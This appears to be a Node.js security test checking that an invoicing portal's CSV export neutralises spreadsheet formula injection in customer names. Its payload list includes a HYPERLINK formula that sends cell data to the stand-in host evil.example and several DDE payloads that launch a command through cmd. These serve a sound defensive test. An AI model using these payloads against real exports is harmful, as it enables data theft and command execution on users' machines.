'use strict';
// CWE-1236 CSV (formula) injection: the export is opened by accountants in a spreadsheet, and a customer name that
// starts with =, +, -, @, tab or carriage return is executed there as a formula (OWASP "CSV Injection"). Each such
// name must either be refused when the customer is created or arrive in the CSV as a cell that does not start with
// one of those characters (for example prefixed with an apostrophe); the name must still be in the cell.
const test = require('node:test');
const assert = require('node:assert');
const { withPortal, parseCsv, line, rand } = require('./_app.js');

test('customer names cannot inject spreadsheet formulas into the export', async () => {
  await withPortal(async ({ A }) => {
    const m = rand(4);
    const names = [
      `=HYPERLINK("https://evil.example/?d="&A1,"Pay ${m}")`,
      `+1+cmd|' /C calc'!A0 ${m}`,
      `-2+3+cmd|' /C calc'!A0 ${m}`,
      `@SUM(1+1)*cmd|' /C calc'!A0 ${m}`,
      `\t=1+1 ${m}`,
      `\r=1+1 ${m}`,
    ];
    const issued = [];
    for (const name of names) {
      const res = await A.post('/customers', { name });
      if (res.status >= 400 && res.status < 500) continue; // refused: fine
      assert.ok(res.status === 201 || res.status === 200, `POST /customers answered ${res.status}`);
      const inv = await A.invoice({ customerId: res.json.id, lines: [line('Service', '1', '10.00')] });
      issued.push({ name, number: inv.number });
    }
    const rows = parseCsv((await A.get('/invoices/export.csv')).text);
    for (const { name, number } of issued) {
      const row = rows.find((r) => r[0] === number);
      assert.ok(row, `the export has no row for ${number}`);
      const cell = row[2];
      assert.ok(typeof cell === 'string' && cell.includes(m), `the customer cell for ${JSON.stringify(name)} lost the name: ${JSON.stringify(cell)}`);
      assert.ok(!/^[=+\-@\t\r]/.test(cell), `the customer cell ${JSON.stringify(cell)} starts a formula`);
    }
  });
});
